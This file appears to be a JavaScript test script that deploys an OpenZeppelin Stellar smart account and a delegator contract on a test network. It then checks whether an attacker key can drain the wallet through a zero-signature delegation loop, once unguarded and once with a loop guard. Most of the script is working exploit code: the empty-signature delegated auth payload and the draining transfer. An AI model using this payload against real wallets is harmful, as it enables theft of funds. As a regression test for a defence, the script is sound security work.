// Day-1 kill test, step 1 on a real node: the zero-signature loop between a
// stock OpenZeppelin smart account (stellar-accounts 0.8.0) and a native
// CAP-71 delegator, then the same attack against the Knotless loop guard.
// Usage: node loop.mjs <rpcUrl> <oz.wasm> <member.wasm>
import fs from "node:fs";
import {
  Keypair, rpc, TransactionBuilder, Operation, Asset, Address, nativeToScVal,
  scValToNative, xdr, buildWithDelegatesEntry, hash,
} from "@stellar/stellar-sdk";

const [RPC, OZ, MEMBER] = process.argv.slice(2);
const server = new rpc.Server(RPC, { allowHttp: RPC.startsWith("http://") });
const { passphrase, friendbotUrl } = await server.getNetwork();
const XLM = 10_000_000n;
const deployer = Keypair.random(), attacker = Keypair.random();
for (const k of [deployer, attacker]) await fetch(`${friendbotUrl}?addr=${k.publicKey()}`);
const sac = Asset.native().contractId(passphrase);

async function send(src, op) {
  let tx = new TransactionBuilder(await server.getAccount(src.publicKey()), { fee: "10000000", networkPassphrase: passphrase })
    .addOperation(op).setTimeout(60).build();
  const sim = await server.simulateTransaction(tx);
  if (rpc.Api.isSimulationError(sim)) throw new Error((sim.error.match(/Error\([^)]*\)/) ?? [sim.error.slice(0, 200)])[0]);
  tx = rpc.assembleTransaction(tx, sim).build(); tx.sign(src);
  const sent = await server.sendTransaction(tx);
  if (sent.status === "ERROR") throw new Error("send " + JSON.stringify(sent.errorResult));
  const res = await server.pollTransaction(sent.hash, { attempts: 30 });
  if (res.status !== "SUCCESS") throw new Error("tx " + res.status);
  return res;
}
const A = (s) => nativeToScVal(Address.fromString(s));
const call = (contract, fn, args) => Operation.invokeContractFunction({ contract, function: fn, args });
let salt = 1;
async function deploy(wasm, args) {
  await send(deployer, Operation.uploadContractWasm({ wasm }));
  const r = await send(deployer, Operation.createCustomContract({ address: Address.fromString(deployer.publicKey()), wasmHash: hash(wasm), salt: Buffer.alloc(32, salt++), constructorArgs: args }));
  return Address.fromScVal(r.returnValue).toString();
}
const bal = async (who) => {
  const tx = new TransactionBuilder(await server.getAccount(deployer.publicKey()), { fee: "100", networkPassphrase: passphrase })
    .addOperation(call(sac, "balance", [A(who)])).setTimeout(60).build();
  return Number(scValToNative((await server.simulateTransaction(tx)).result.retval) / XLM);
};

async function scenario(guard) {
  const member = await deploy(fs.readFileSync(MEMBER), [xdr.ScVal.scvBool(guard)]);
  const shared = await deploy(fs.readFileSync(OZ), [A(member)]);
  await send(deployer, call(member, "allow", [A(shared)]));
  await send(deployer, call(sac, "transfer", [A(deployer.publicKey()), A(member), nativeToScVal(100n * XLM, { type: "i128" })]));

  // The attacker holds no key of member or shared. The OZ "signature" names
  // Delegated(member) with EMPTY signature bytes.
  const ozPayload = xdr.ScVal.scvMap([
    new xdr.ScMapEntry({ key: xdr.ScVal.scvSymbol("context_rule_ids"), val: xdr.ScVal.scvVec([xdr.ScVal.scvU32(0)]) }),
    new xdr.ScMapEntry({ key: xdr.ScVal.scvSymbol("signers"), val: xdr.ScVal.scvMap([
      new xdr.ScMapEntry({ key: xdr.ScVal.scvVec([xdr.ScVal.scvSymbol("Delegated"), A(member)]), val: xdr.ScVal.scvBytes(Buffer.alloc(0)) }),
    ]) }),
  ]);
  const steal = call(sac, "transfer", [A(member), A(attacker.publicKey()), nativeToScVal(100n * XLM, { type: "i128" })]);
  let tx = new TransactionBuilder(await server.getAccount(attacker.publicKey()), { fee: "10000000", networkPassphrase: passphrase })
    .addOperation(steal).setTimeout(60).build();
  const sim = await server.simulateTransaction(tx);
  const until = (await server.getLatestLedger()).sequence + 100;
  const entry = buildWithDelegatesEntry({ entry: sim.result.auth[0], validUntilLedgerSeq: until, delegates: [{ address: shared, signature: ozPayload }] });
  const before = await bal(attacker.publicKey());
  let outcome;
  try {
    await send(attacker, Operation.invokeHostFunction({ func: tx.operations[0].func, auth: [entry] }));
    outcome = "DRAINED with zero signatures";
  } catch (e) { outcome = "refused (" + e.message + ")"; }
  const gained = (await bal(attacker.publicKey())) - before;
  console.log(`${guard ? "GUARDED  " : "UNGUARDED"} member wallet: ${outcome}; attacker net change ${gained.toFixed(2)} XLM; member left ${await bal(member)} XLM`);
  return outcome.startsWith("DRAINED");
}
const drained = await scenario(false);
const guardedDrained = await scenario(true);
const ok = drained && !guardedDrained;
console.log(ok ? "LOOP KILL TEST: PASS (hazard is real on-chain; guard stops it)" : "LOOP KILL TEST: FAIL");
process.exit(ok ? 0 : 1);
